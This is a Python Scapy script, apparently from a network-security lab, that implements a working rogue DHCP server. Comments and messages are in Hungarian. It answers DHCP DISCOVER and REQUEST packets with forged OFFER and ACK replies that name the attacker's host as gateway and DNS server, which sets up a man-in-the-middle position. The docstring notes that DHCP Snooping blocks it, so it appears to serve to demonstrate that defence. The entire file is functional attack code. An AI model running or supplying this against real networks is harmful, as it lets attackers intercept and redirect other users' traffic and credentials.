#!/usr/bin/env python3
r"""Rogue DHCP server: OFFER/ACK csomagokkal a támadót hirdeti gateway-nek és DNS-nek.
DHCP Snooping után ezek az untrusted porton eldobódnak.

Futtatás (Linux/macOS): sudo python rogue_dhcp.py eth0 [rogue_ip] [gateway_ip]
Futtatás (Windows): emelt PowerShellben
  & .\.venv\Scripts\python.exe attacker\rogue_dhcp.py "Ethernet" [rogue_ip] [gateway_ip]

  rogue_ip    - DHCP server id / forrás-IP (alapértelmezés: az interfész IP-e)
  gateway_ip  - a klienseknek átadott gateway/DNS (alapértelmezés: rogue_ip)
"""
import sys
from scapy.all import Ether, IP, UDP, BOOTP, DHCP, sendp, sniff, conf

from _common import pick_iface, mac_of, ip_of, sniff_forever, ensure_utf8_stdout, ensure_privileges

POOL = [f"172.16.10.{i}" for i in range(100, 200)]
assigned = {}


def _dhcp_options(pkt):
    if not pkt.haslayer(DHCP):
        return {}
    return dict(x for x in pkt[DHCP].options if isinstance(x, tuple))


def handle_dhcp(pkt, iface, rogue_ip, gateway_ip):
    if not pkt.haslayer(UDP) or pkt[UDP].dport != 67 or not pkt.haslayer(BOOTP):
        return
    opts = _dhcp_options(pkt)
    msg_type = opts.get("message-type")
    if msg_type not in (1, 3):  # 1=DISCOVER, 3=REQUEST
        return

    cli_mac = pkt[Ether].src
    offer_ip = assigned.setdefault(cli_mac, POOL[len(assigned) % len(POOL)])

    # Only ACK requests that select us (or renew our offered IP).
    if msg_type == 3:
        requested = opts.get("requested_addr") or pkt[BOOTP].ciaddr or offer_ip
        server_id = opts.get("server_id")
        if server_id and str(server_id) != rogue_ip:
            return
        if str(requested) != offer_ip:
            return
        reply_type = 5  # ACK
        label = "ACK"
    else:
        reply_type = 2  # OFFER
        label = "OFFER"

    # Broadcast reply is safest before the client has an accepted lease.
    resp = (Ether(src=mac_of(iface), dst="ff:ff:ff:ff:ff:ff") /
            IP(src=rogue_ip, dst="255.255.255.255") / UDP(sport=67, dport=68) /
            BOOTP(op=2, yiaddr=offer_ip, siaddr=rogue_ip,
                  chaddr=pkt[BOOTP].chaddr, xid=pkt[BOOTP].xid, flags=pkt[BOOTP].flags) /
            DHCP(options=[("message-type", reply_type), ("server_id", rogue_ip),
                          ("subnet_mask", "255.255.255.0"),
                          ("router", gateway_ip),
                          ("name_server", gateway_ip),
                          ("lease_time", 3600), "end"]))
    sendp(resp, verbose=0, iface=iface)
    print(f"[+] {label} sent to {cli_mac} -> {offer_ip} gw={gateway_ip} "
          f"dns={gateway_ip} (server={rogue_ip})")


def main():
    ensure_utf8_stdout()
    ensure_privileges()
    iface = pick_iface(sys.argv[1] if len(sys.argv) > 1 else None)
    conf.iface = iface
    iface_ip = ip_of(iface)
    rogue_ip = sys.argv[2] if len(sys.argv) > 2 else iface_ip
    gateway_ip = sys.argv[3] if len(sys.argv) > 3 else rogue_ip
    if not rogue_ip or rogue_ip == "0.0.0.0":
        print("[HIBA] Nem sikerült felismerni az interfész IP-címét. "
              "Add meg a rogue_ip-t paraméterként.", file=sys.stderr)
        sys.exit(1)
    print(f"[*] Rogue DHCP figyel a(z) {iface} interfészen ({iface_ip}).")
    print(f"[*] gw/dns={gateway_ip}, server_id={rogue_ip}. Ctrl+C a leállításhoz.")
    try:
        sniff_forever(iface=iface, filter="udp and (port 67 or 68)",
                      prn=lambda pkt: handle_dhcp(pkt, iface, rogue_ip, gateway_ip))
    except KeyboardInterrupt:
        print("\n[!] Leállítva.")


if __name__ == "__main__":
    main()
